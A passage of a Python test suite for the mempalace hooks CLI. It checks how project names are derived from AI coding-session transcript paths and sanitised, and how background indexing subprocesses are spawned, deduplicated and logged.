    # tmp_path leaks into the path before .claude/projects, so the regex
    # won't match and we hit the wing_sessions default. The point of this
    # test: the cwd reader doesn't crash and returns None cleanly.
    result = _wing_from_transcript_path(str(transcript))
    assert result == "sessions"


def test_wing_from_transcript_path_cwd_handles_malformed_jsonl(tmp_path):
    """Malformed JSON lines must not crash the wing extraction."""
    project_dir = tmp_path / "-Users-me-broken-project"
    project_dir.mkdir()
    transcript = project_dir / "session.jsonl"
    transcript.write_text(
        "this is not json at all\n"
        '{"type":"broken",\n'  # truncated mid-record
        '{"type":"valid","cwd":"/Users/me/git/clean-name","content":"ok"}\n',
        encoding="utf-8",
    )
    assert _wing_from_transcript_path(str(transcript)) == "clean_name"


def test_wing_from_transcript_path_cwd_handles_missing_file():
    """Nonexistent transcript path falls back cleanly to the encoded heuristic."""
    path = "/Users/me/.claude/projects/-Users-me-claude-code/does-not-exist.jsonl"
    assert _wing_from_transcript_path(path) == "claude_code"


def test_wing_from_transcript_path_cwd_handles_non_string_cwd(tmp_path):
    """A cwd field that isn't a string (e.g. null, number) must be skipped."""
    project_dir = tmp_path / "-Users-me-fallback-name"
    project_dir.mkdir()
    transcript = project_dir / "session.jsonl"
    transcript.write_text(
        '{"type":"x","cwd":null}\n'
        '{"type":"x","cwd":42}\n'
        '{"type":"x","cwd":"/Users/me/git/proper-name"}\n',
        encoding="utf-8",
    )
    assert _wing_from_transcript_path(str(transcript)) == "proper_name"


def test_wing_from_transcript_path_uses_codex_session_meta_payload_cwd(tmp_path):
    """A Codex rollout records cwd only on its session_meta payload; that is
    the project, not the date-bucketed ``sessions/YYYY/MM/DD`` folder."""
    day_dir = tmp_path / ".codex" / "sessions" / "2026" / "10" / "28"
    day_dir.mkdir(parents=True)
    transcript = day_dir / "rollout-2026-10-28T21-13-25-abc.jsonl"
    transcript.write_text(
        '{"type":"session_meta","payload":{"id":"abc","cwd":"/home/me/git/codex-project"}}\n'
        '{"type":"event_msg","payload":{"type":"user_message","message":"hi"}}\n',
        encoding="utf-8",
    )
    assert _wing_from_transcript_path(str(transcript)) == "codex_project"


def test_wing_from_transcript_path_top_level_cwd_wins_over_payload(tmp_path):
    """A top-level cwd keeps precedence on a line that also has a payload."""
    project_dir = tmp_path / "-Users-me-x"
    project_dir.mkdir()
    transcript = project_dir / "session.jsonl"
    transcript.write_text(
        '{"type":"x","cwd":"/Users/me/git/top-level","payload":{"cwd":"/Users/me/git/nested"}}\n',
        encoding="utf-8",
    )
    assert _wing_from_transcript_path(str(transcript)) == "top_level"


def test_wing_from_transcript_path_ignores_non_string_payload_cwd(tmp_path):
    """A non-string payload cwd is skipped like a non-string top-level one."""
    project_dir = tmp_path / "-Users-me-x"
    project_dir.mkdir()
    transcript = project_dir / "session.jsonl"
    transcript.write_text(
        '{"type":"session_meta","payload":{"cwd":42}}\n'
        '{"type":"session_meta","payload":{"cwd":"/Users/me/git/later-name"}}\n',
        encoding="utf-8",
    )
    assert _wing_from_transcript_path(str(transcript)) == "later_name"


# --- _wing_slug: special-character project dirs (e.g. +project) ---


def test_wing_slug_strips_leading_plus():
    """Regression: a ``+``-prefixed folder (e.g. ``+project``) leaked ``+`` into the
    slug, producing ``wing_+project`` which ``sanitize_name`` rejects — silently
    breaking diary auto-save for that project."""
    assert _wing_slug("+project") == "project"


def test_wing_slug_replaces_inner_special_chars():
    assert _wing_slug("foo+bar") == "foo_bar"


def test_wing_slug_preserves_space_and_hyphen_behavior():
    # spaces and hyphens still collapse to underscores (no regression)
    assert _wing_slug("React Native") == "react_native"
    assert _wing_slug("claude-code") == "claude_code"


def test_wing_slug_preserves_existing_valid_names():
    """Backward compatibility: a name that already produced a valid wing keeps the
    same slug, so previously-filed diary entries aren't orphaned (AGENTS.md: never
    destroy existing data). ``.`` and ``'`` are both accepted by sanitize_name and
    must survive."""
    assert _wing_slug("myapp") == "myapp"
    assert _wing_slug("my.app") == "my.app"
    assert _wing_slug("v1.2.3") == "v1.2.3"
    assert _wing_slug("o'brien") == "o'brien"


def test_wing_slug_collapses_double_dots():
    """``..`` must collapse — sanitize_name rejects it as path traversal."""
    assert _wing_slug("my..app") == "my.app"
    assert _wing_slug("..hidden..") == "hidden"


def test_wing_slug_caps_length_for_sanitize_name():
    """sanitize_name rejects names over 128 chars; the slug stays short enough that
    wing_<slug> never trips that limit, even for very long directory names."""
    slug = _wing_slug("a" * 500)
    assert len(slug) <= 120
    sanitize_name(f"wing_{slug}")  # must not raise


def test_wing_slug_falls_back_to_sessions_when_empty():
    # names made entirely of disallowed characters reduce to nothing
    assert _wing_slug("+") == "sessions"
    assert _wing_slug("@#$") == "sessions"


def test_wing_from_transcript_path_cwd_plus_prefixed_dir(tmp_path):
    """Reporter's case: a ``+``-prefixed working directory must yield a sanitizable
    wing (``wing_project``), not the rejected ``wing_+project``."""
    project_dir = tmp_path / "encoded-dir"
    project_dir.mkdir()
    transcript = project_dir / "session.jsonl"
    transcript.write_text(
        '{"type":"user","cwd":"/Users/me/code/+project","content":"hi"}\n',
        encoding="utf-8",
    )
    assert _wing_from_transcript_path(str(transcript)) == "project"


def test_wing_from_transcript_path_legacy_plus_prefixed_project():
    """Legacy ``-Projects-<name>`` path with a ``+``-prefixed project folder."""
    path = "/Users/me/foo/-Projects-+app/session.jsonl"
    assert _wing_from_transcript_path(path) == "app"


@given(st.text(min_size=1, max_size=300))
def test_wing_slug_always_yields_sanitizable_wing(name):
    """Property: for ANY non-empty input, ``wing_<slug>`` must pass sanitize_name —
    the entire contract of the helper (a rejected wing silently breaks auto-save)."""
    wing = f"wing_{_wing_slug(name)}"
    assert sanitize_name(wing) == wing


# --- _log ---


def test_output_writes_to_real_stdout_fd_when_mcp_server_loaded():
    """_output() must reach fd 1 even when mcp_server has redirected sys.stdout."""
    import types

    fake_module = types.ModuleType("mempalace.mcp_server")

    read_fd, write_fd = os.pipe()
    try:
        fake_module._REAL_STDOUT_FD = write_fd
        with patch.dict("sys.modules", {"mempalace.mcp_server": fake_module}):
            from mempalace.hooks_cli import _output

            _output({"systemMessage": "test"})

        os.close(write_fd)
        written = b""
        while True:
            chunk = os.read(read_fd, 4096)
            if not chunk:
                break
            written += chunk
    finally:
        os.close(read_fd)

    data = json.loads(written.decode())
    assert data["systemMessage"] == "test"


def test_output_falls_back_to_fd1_when_mcp_server_absent():
    """_output() writes to fd 1 directly when mcp_server is not loaded."""
    read_fd, write_fd = os.pipe()
    try:
        orig_fd1 = os.dup(1)
        os.dup2(write_fd, 1)
        os.close(write_fd)
        try:
            modules_without_mcp = {
                k: v for k, v in __import__("sys").modules.items() if "mcp_server" not in k
            }
            with patch.dict("sys.modules", modules_without_mcp, clear=True):
                from mempalace.hooks_cli import _output

                _output({"continue": True})
        finally:
            os.dup2(orig_fd1, 1)
            os.close(orig_fd1)
    except Exception:
        os.close(read_fd)
        raise

    written = b""
    while True:
        chunk = os.read(read_fd, 4096)
        if not chunk:
            break
        written += chunk
    os.close(read_fd)

    data = json.loads(written.decode())
    assert data["continue"] is True


def test_log_writes_to_hook_log(tmp_path):
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        _log("test message")
    log_path = tmp_path / "hook.log"
    assert log_path.is_file()
    content = log_path.read_text()
    assert "test message" in content


def test_log_oserror_is_silenced(tmp_path):
    """_log should not raise if the directory cannot be created."""
    with patch("mempalace.hooks_cli.STATE_DIR", Path("/nonexistent/deeply/nested/dir")):
        # Should not raise
        _log("this will fail silently")


# --- _maybe_auto_ingest ---


def test_maybe_auto_ingest_no_env(tmp_path):
    """Without MEMPAL_DIR or transcript_path, does nothing."""
    with patch.dict("os.environ", {}, clear=True):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            _maybe_auto_ingest()  # should not raise


def test_maybe_auto_ingest_with_env(tmp_path):
    """With MEMPAL_DIR set, spawns mine in projects mode against that dir."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"):
                with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                    _maybe_auto_ingest()
                    mock_popen.assert_called_once()
                    cmd = mock_popen.call_args[0][0]
                    assert "mine" in cmd
                    assert str(mempal_dir.resolve()) in cmd
                    assert cmd[cmd.index("--mode") + 1] == "projects"


def test_maybe_auto_ingest_daemon_opt_in_submits_job(tmp_path):
    """Daemon-enabled hooks submit a background mine instead of spawning one."""
    mempal_dir = tmp_path / "project"
    palace_dir = tmp_path / "palace"
    mempal_dir.mkdir()
    palace_dir.mkdir()
    env = {
        "MEMPAL_DIR": str(mempal_dir),
        "MEMPALACE_HOOKS_DAEMON": "yes",
        "MEMPALACE_PALACE_PATH": str(palace_dir),
    }
    with patch.dict("os.environ", env):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._daemon_available", return_value=True):
                with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                    with patch(
                        "mempalace.daemon.submit_job", return_value={"id": "job"}
                    ) as mock_submit:
                        _maybe_auto_ingest()

    mock_popen.assert_not_called()
    mock_submit.assert_called_once()
    assert mock_submit.call_args.args[0] == "mine"
    assert mock_submit.call_args.args[1]["source"] == str(mempal_dir.resolve())
    assert mock_submit.call_args.kwargs["wait"] is False


def test_maybe_auto_ingest_uses_mempalace_python(tmp_path):
    """Spawned mine command uses _mempalace_python(), not bare sys.executable.

    Hook subprocesses inherit the harness PATH which on GUI-launched
    Claude Code may resolve to a system Python without chromadb. The
    interpreter used here must be the same one the hook itself runs
    under (typically the venv that owns mempalace).
    """
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"):
                with patch(
                    "mempalace.hooks_cli._mempalace_python", return_value="/fake/venv/python"
                ):
                    with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                        _maybe_auto_ingest()
                        cmd = mock_popen.call_args[0][0]
                        assert cmd[0] == "/fake/venv/python"


def test_mine_sync_with_env_uses_projects_mode(tmp_path):
    """Precompact sync path uses projects mode when MEMPAL_DIR is set."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli.subprocess.run") as mock_run:
                _mine_sync()
                mock_run.assert_called_once()
                cmd = mock_run.call_args[0][0]
                assert cmd[cmd.index("--mode") + 1] == "projects"


def test_mine_sync_daemon_lock_deferral_is_not_reported_as_a_failure(tmp_path):
    """The precompact sync path waits (wait=True, timeout=60) but is documented as
    living under the harness 30s ceiling, so a job it can never see go terminal is
    doubly bad here: without stop_on_lock_deferral it burns past the ceiling and
    then logs a failure for work the daemon still holds and will run."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    parked = {
        "id": "job-parked",
        "state": "queued",
        "error": {
            "error_class": "LockHeldByOtherProcess",
            "message": "palace /p is held by PID 999 (mempalace-mcp)",
        },
        "result": None,
    }
    env = {"MEMPAL_DIR": str(mempal_dir), "MEMPALACE_HOOKS_DAEMON": "yes"}
    with patch.dict("os.environ", env):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._daemon_available", return_value=True):
                with patch("mempalace.daemon.submit_job", return_value=parked) as mock_submit:
                    with patch("mempalace.hooks_cli._log") as mock_log:
                        with patch("mempalace.hooks_cli.subprocess.run") as mock_run:
                            _mine_sync()

    assert mock_submit.call_args.kwargs["stop_on_lock_deferral"] is True
    mock_run.assert_not_called()  # the daemon owns it; spawning a mine would double-write

    logged = " ".join(str(c.args[0]) for c in mock_log.call_args_list)
    assert "deferred" in logged
    assert "PID 999" in logged
    assert "Daemon sync mine failed" not in logged, "a parked job is not a failure"


def test_mine_sync_daemon_wait_timeout_is_not_reported_as_a_failure(tmp_path):
    """A sync mine the daemon accepted but did not finish within the 60s wait is
    still queued or running there, so the precompact path reports it as pending
    and does not spawn its own mine of the same directory (#2757)."""
    from mempalace.daemon import DaemonWaitTimeout

    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    env = {"MEMPAL_DIR": str(mempal_dir), "MEMPALACE_HOOKS_DAEMON": "yes"}
    with patch.dict("os.environ", env):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._daemon_available", return_value=True):
                with patch(
                    "mempalace.daemon.submit_job",
                    side_effect=DaemonWaitTimeout("job-slow-mine", "running"),
                ):
                    with patch("mempalace.hooks_cli._log") as mock_log:
                        with patch("mempalace.hooks_cli.subprocess.run") as mock_run:
                            _mine_sync()

    mock_run.assert_not_called()
    logged = " ".join(str(c.args[0]) for c in mock_log.call_args_list)
    assert "Daemon sync mine still running: job job-slow-mine" in logged
    assert "failed" not in logged


def test_mine_sync_uses_mempalace_python(tmp_path):
    """Sync mine command uses _mempalace_python(), not bare sys.executable."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._mempalace_python", return_value="/fake/venv/python"):
                with patch("mempalace.hooks_cli.subprocess.run") as mock_run:
                    _mine_sync()
                    cmd = mock_run.call_args[0][0]
                    assert cmd[0] == "/fake/venv/python"


def test_claim_mine_slot_writes_live_placeholder_pid(tmp_path):
    """Regression #1443: claimed slots must not be empty during spawn startup."""
    cmd = ["mempalace", "mine", "/tmp/proj", "--mode", "projects"]
    pid_dir = tmp_path / "mine_pids"

    with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
        pid_file = _claim_mine_slot(cmd)

        assert pid_file == _pid_file_for_cmd(cmd)
        # Format: "{pid} {unix_timestamp}" — first token must be our PID.
        content = pid_file.read_text().strip()
        assert content.split()[0] == str(os.getpid())
        assert _mine_already_running(cmd) is True
        assert _claim_mine_slot(cmd) is None


def test_claim_mine_slot_reclaimed_slot_writes_live_placeholder_pid(tmp_path):
    """Regression #1443: stale-slot reclaim must also write a live placeholder."""
    cmd = ["mempalace", "mine", "/tmp/proj", "--mode", "projects"]
    pid_dir = tmp_path / "mine_pids"

    with (
        patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir),
        patch("mempalace.hooks_cli._pid_alive", return_value=False),
    ):
        pid_file = _pid_file_for_cmd(cmd)
        pid_file.parent.mkdir(parents=True, exist_ok=True)
        pid_file.write_text("12345")

        reclaimed = _claim_mine_slot(cmd)

        assert reclaimed == pid_file
        # Format: "{pid} {unix_timestamp}" — first token must be our PID.
        assert pid_file.read_text().strip().split()[0] == str(os.getpid())


def test_maybe_auto_ingest_ignores_transcript_arg_path(tmp_path):
    """_maybe_auto_ingest does NOT mine the transcript directory.

    Transcript convos are handled by _ingest_transcript (called separately
    in hook handlers). _maybe_auto_ingest only handles MEMPAL_DIR — even
    when invoked in a context where a transcript is also being processed,
    no second spawn for the transcript dir should appear here.
    """
    convo_dir = tmp_path / "convos"
    convo_dir.mkdir()
    transcript = convo_dir / "session.jsonl"
    transcript.write_text("")
    with patch.dict("os.environ", {}, clear=True):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"):
                with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                    _maybe_auto_ingest()
                    mock_popen.assert_not_called()


def test_mine_sync_ignores_transcript(tmp_path):
    """_mine_sync does not run a convos mine for the transcript dir.

    The precompact transcript ingest is the responsibility of
    _ingest_transcript; routing it through _mine_sync would stack a
    second 60s timeout against the harness 30s ceiling.
    """
    convo_dir = tmp_path / "convos"
    convo_dir.mkdir()
    transcript = convo_dir / "session.jsonl"
    transcript.write_text("")
    with patch.dict("os.environ", {}, clear=True):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli.subprocess.run") as mock_run:
                _mine_sync()
                mock_run.assert_not_called()


def test_maybe_auto_ingest_oserror(tmp_path):
    """OSError during subprocess spawn is silenced."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"):
                with patch("mempalace.hooks_cli.subprocess.Popen", side_effect=OSError("fail")):
                    _maybe_auto_ingest()  # should not raise


def test_maybe_auto_ingest_skips_when_mine_running(tmp_path):
    """Does not spawn a new mine process if a mine for the same target is alive."""
    mempal_dir = tmp_path / "project"
    mempal_dir.mkdir()
    pid_dir = tmp_path / "mine_pids"
    with patch.dict("os.environ", {"MEMPAL_DIR": str(mempal_dir)}):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
                # Pre-populate the per-target slot with a live PID (our own).
                from mempalace.hooks_cli import _pid_file_for_cmd

                cmd = [
                    sys.executable,
                    "-m",
                    "mempalace",
                    "mine",
                    str(mempal_dir.resolve()),
                    "--mode",
                    "projects",
                ]
                pid_file = _pid_file_for_cmd(cmd)
                pid_file.parent.mkdir(parents=True, exist_ok=True)
                import time as _time

                pid_file.write_text(f"{os.getpid()} {int(_time.time())}")
                with patch("mempalace.hooks_cli._mempalace_python", return_value=sys.executable):
                    with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                        _maybe_auto_ingest()
                        mock_popen.assert_not_called()


# --- _detached_popen_kwargs ---


def test_detached_popen_kwargs_posix(monkeypatch):
    """On POSIX, kwargs include start_new_session so the child detaches."""
    from mempalace.hooks_cli import _detached_popen_kwargs

    monkeypatch.setattr("mempalace.hooks_cli.os.name", "posix")
    kwargs = _detached_popen_kwargs()
    assert kwargs.get("start_new_session") is True
    assert kwargs.get("stdin") is subprocess.DEVNULL
    assert kwargs.get("close_fds") is True
    assert "creationflags" not in kwargs


def test_detached_popen_kwargs_windows(monkeypatch):
    """On Windows, the miner child gets a hidden console (CREATE_NO_WINDOW),
    not a detached/no-console child (DETACHED_PROCESS).

    DETACHED_PROCESS gave the child no console at all, which caused any
    console grandchild it spawned to allocate a fresh *visible* window
    (#1783). CREATE_NO_WINDOW gives a real-but-invisible console that all
    descendants inherit, so nothing flashes — while still fixing the
    #1268 hang (stdin=DEVNULL, close_fds, explicit stdout/stderr redirect,
    and CREATE_NEW_PROCESS_GROUP for the signal boundary are unchanged).
    Per the Win32 CreateProcess docs CREATE_NO_WINDOW is ignored when OR'd
    with DETACHED_PROCESS, so the two must be mutually exclusive.
    """
    from mempalace.hooks_cli import _detached_popen_kwargs

    monkeypatch.setattr("mempalace.hooks_cli.os.name", "nt")
    # Simulate Windows-only Popen flag constants on the imported subprocess
    # module so getattr() picks them up cross-platform.
    monkeypatch.setattr(
        "mempalace.hooks_cli.subprocess.CREATE_NO_WINDOW", 0x08000000, raising=False
    )
    monkeypatch.setattr(
        "mempalace.hooks_cli.subprocess.DETACHED_PROCESS", 0x00000008, raising=False
    )
    monkeypatch.setattr(
        "mempalace.hooks_cli.subprocess.CREATE_NEW_PROCESS_GROUP", 0x00000200, raising=False
    )
    kwargs = _detached_popen_kwargs()
    assert kwargs.get("stdin") is subprocess.DEVNULL
    assert kwargs.get("close_fds") is True
    flags = kwargs.get("creationflags", 0)
    assert flags & 0x08000000, "CREATE_NO_WINDOW must be set"
    assert not (flags & 0x00000008), (
        "DETACHED_PROCESS must NOT be set (it suppresses CREATE_NO_WINDOW)"
    )
    assert flags & 0x00000200, "CREATE_NEW_PROCESS_GROUP must be set"


def test_spawn_mine_uses_detached_kwargs(tmp_path):
    """_spawn_mine forwards detached kwargs so the hook can exit cleanly."""
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"):
            with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                mock_popen.return_value.pid = 9999
                from mempalace.hooks_cli import _spawn_mine

                _spawn_mine(["mempalace", "mine", "/tmp/x"])
                kwargs = mock_popen.call_args.kwargs
                # The exact key set varies by platform; assert on the
                # shared invariants that protect against the Windows hang.
                assert kwargs.get("stdin") is subprocess.DEVNULL
                assert kwargs.get("close_fds") is True


def test_spawn_mine_skips_when_target_running(tmp_path):
    """A second spawn for the same cmd target while the first is alive must skip."""
    import time as _time

    pid_dir = tmp_path / "mine_pids"
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
            from mempalace.hooks_cli import _pid_file_for_cmd, _spawn_mine

            cmd = ["mempalace", "mine", "/tmp/proj", "--mode", "projects"]
            pid_file = _pid_file_for_cmd(cmd)
            pid_file.parent.mkdir(parents=True, exist_ok=True)
            pid_file.write_text(f"{os.getpid()} {int(_time.time())}")  # live PID, fresh

            with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                _spawn_mine(cmd)
                mock_popen.assert_not_called()


def test_spawn_mine_distinct_targets_dont_block_each_other(tmp_path):
    """Two spawn calls for *different* targets both proceed."""
    pid_dir = tmp_path / "mine_pids"
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
            with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                from mempalace.hooks_cli import _spawn_mine

                mock_popen.return_value.pid = 1111
                _spawn_mine(["mempalace", "mine", "/tmp/a", "--mode", "projects"])
                mock_popen.return_value.pid = 2222
                _spawn_mine(["mempalace", "mine", "/tmp/b", "--mode", "projects"])
                assert mock_popen.call_count == 2


def test_spawn_mine_reclaims_stale_slot(tmp_path):
    """A slot pointing at a dead PID is reclaimed silently."""
    pid_dir = tmp_path / "mine_pids"
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
            from mempalace.hooks_cli import _pid_file_for_cmd, _spawn_mine

            cmd = ["mempalace", "mine", "/tmp/proj", "--mode", "projects"]
            pid_file = _pid_file_for_cmd(cmd)
            pid_file.parent.mkdir(parents=True, exist_ok=True)
            pid_file.write_text("999999999")  # dead PID

            with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                mock_popen.return_value.pid = 4242
                _spawn_mine(cmd)
                mock_popen.assert_called_once()
                # New PID is recorded in the reclaimed slot (format: "{pid} {timestamp}").
                content = pid_file.read_text().strip()
                assert content.split()[0] == "4242"


def test_spawn_mine_releases_slot_on_oserror(tmp_path):
    """If Popen raises OSError, the claimed slot must be released."""
    pid_dir = tmp_path / "mine_pids"
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
            from mempalace.hooks_cli import _pid_file_for_cmd, _spawn_mine

            cmd = ["mempalace", "mine", "/tmp/proj", "--mode", "projects"]
            pid_file = _pid_file_for_cmd(cmd)

            with patch("mempalace.hooks_cli.subprocess.Popen", side_effect=OSError("spawn fail")):
                with pytest.raises(OSError):
                    _spawn_mine(cmd)
                assert not pid_file.exists(), (
                    "slot must be released so the next hook fire isn't permanently blocked"
                )


def test_spawn_mine_passes_pid_file_env_var(tmp_path):
    """The child inherits MEMPALACE_MINE_PID_FILE so its cleanup hook can find the slot."""
    pid_dir = tmp_path / "mine_pids"
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
            with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                mock_popen.return_value.pid = 5555
                from mempalace.hooks_cli import _pid_file_for_cmd, _spawn_mine

                cmd = ["mempalace", "mine", "/tmp/x", "--mode", "projects"]
                _spawn_mine(cmd)
                child_env = mock_popen.call_args.kwargs.get("env", {})
                expected = str(_pid_file_for_cmd(cmd))
                assert child_env.get("MEMPALACE_MINE_PID_FILE") == expected


def test_ingest_transcript_uses_detached_kwargs(tmp_path):
    """_ingest_transcript spawns the convos mine with detach kwargs."""
    transcript = tmp_path / "session.jsonl"
    transcript.write_text("x" * 200)  # > 100 byte gate
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"):
            with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                from mempalace.hooks_cli import _ingest_transcript

                _ingest_transcript(str(transcript))
                assert mock_popen.called
                kwargs = mock_popen.call_args.kwargs
                assert kwargs.get("stdin") is subprocess.DEVNULL
                assert kwargs.get("close_fds") is True


def test_spawn_mine_retries_without_breakaway_when_job_refuses(tmp_path, monkeypatch):
    """A job object without breakaway makes CreateProcess fail with WinError 5.

    _spawn_mine must retry once without CREATE_BREAKAWAY_FROM_JOB and log it.
    """
    breakaway = 0x01000000
    monkeypatch.setattr(
        "mempalace.hooks_cli.subprocess.CREATE_BREAKAWAY_FROM_JOB", breakaway, raising=False
    )
    monkeypatch.setattr(
        "mempalace.hooks_cli._detached_popen_kwargs",
        lambda: {"creationflags": breakaway | 0x08000000},
    )
    proc = MagicMock(pid=4242)
    logs = []
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"):
            with patch("mempalace.hooks_cli._log", side_effect=logs.append):
                with patch(
                    "mempalace.hooks_cli.subprocess.Popen",
                    side_effect=[PermissionError(5, "Access is denied"), proc],
                ) as mock_popen:
                    from mempalace.hooks_cli import _spawn_mine

                    assert _spawn_mine(["mempalace", "mine", "/tmp/x"]) is True
    assert mock_popen.call_count == 2
    first, second = (c.kwargs["creationflags"] for c in mock_popen.call_args_list)
    assert first & breakaway
    assert not (second & breakaway)
    assert second & 0x08000000
    assert any("retrying without CREATE_BREAKAWAY_FROM_JOB" in m for m in logs)


def test_spawn_mine_reraises_when_no_breakaway_flag_to_drop(tmp_path):
    """An OSError with nothing to retry still releases the slot and propagates."""
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"):
            with patch("mempalace.hooks_cli._detached_popen_kwargs", return_value={}):
                with patch(
                    "mempalace.hooks_cli.subprocess.Popen", side_effect=PermissionError("denied")
                ) as mock_popen:
                    from mempalace.hooks_cli import _spawn_mine

                    with pytest.raises(PermissionError):
                        _spawn_mine(["mempalace", "mine", "/tmp/x"])
    assert mock_popen.call_count == 1
    assert not list((tmp_path / "mine_pids").glob("*"))


def test_ingest_transcript_logs_spawn_failure(tmp_path):
    """A refused spawn is logged instead of silently dropped."""
    transcript = tmp_path / "session.jsonl"
    transcript.write_text("x" * 200)
    logs = []
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", tmp_path / "mine_pids"):
            with patch("mempalace.hooks_cli._log", side_effect=logs.append):
                with patch(
                    "mempalace.hooks_cli.subprocess.Popen",
                    side_effect=PermissionError(5, "Access is denied"),
                ):
                    from mempalace.hooks_cli import _ingest_transcript

                    _ingest_transcript(str(transcript))
    assert any("Transcript ingest spawn failed: session.jsonl" in m for m in logs)


def test_ingest_transcript_daemon_opt_in_submits_job(tmp_path):
    transcript = tmp_path / "session.jsonl"
    palace_dir = tmp_path / "palace"
    palace_dir.mkdir()
    transcript.write_text("x" * 200)
    env = {"MEMPALACE_HOOKS_DAEMON": "yes", "MEMPALACE_PALACE_PATH": str(palace_dir)}
    with patch.dict("os.environ", env):
        with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
            with patch("mempalace.hooks_cli._daemon_available", return_value=True):
                with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                    with patch(
                        "mempalace.daemon.submit_job", return_value={"id": "job"}
                    ) as mock_submit:
                        from mempalace.hooks_cli import _ingest_transcript

                        _ingest_transcript(str(transcript))

    mock_popen.assert_not_called()
    mock_submit.assert_called_once()
    payload = mock_submit.call_args.args[1]
    assert payload["source"] == str(transcript.resolve())
    assert payload["mode"] == "convos"
    assert payload["wing"] == "sessions"
    assert payload["keep_wing"] is True


def test_ingest_transcript_skips_when_target_running(tmp_path):
    """Repeated transcript ingests for the same transcript should dedup."""
    transcript = tmp_path / "session.jsonl"
    transcript.write_text("x" * 200)
    pid_dir = tmp_path / "mine_pids"
    with patch("mempalace.hooks_cli.STATE_DIR", tmp_path):
        with patch("mempalace.hooks_cli._MINE_PID_DIR", pid_dir):
            with patch("mempalace.hooks_cli._mempalace_python", return_value=sys.executable):
                from mempalace.hooks_cli import _ingest_transcript, _pid_file_for_cmd

                expected_cmd = [
                    sys.executable,
                    "-m",
                    "mempalace",
                    "mine",
                    str(transcript.resolve()),
                    "--mode",
                    "convos",
                    "--keep-wing",
                    "--wing",
                    "sessions",
                ]
                pid_file = _pid_file_for_cmd(expected_cmd)
                pid_file.parent.mkdir(parents=True, exist_ok=True)
                import time as _time

                pid_file.write_text(f"{os.getpid()} {int(_time.time())}")  # live target, fresh

                with patch("mempalace.hooks_cli.subprocess.Popen") as mock_popen:
                    _ingest_transcript(str(transcript))
                    mock_popen.assert_not_called()


# --- _mine_already_running ---


def _seed_slot(pid_dir, cmd, body: str):
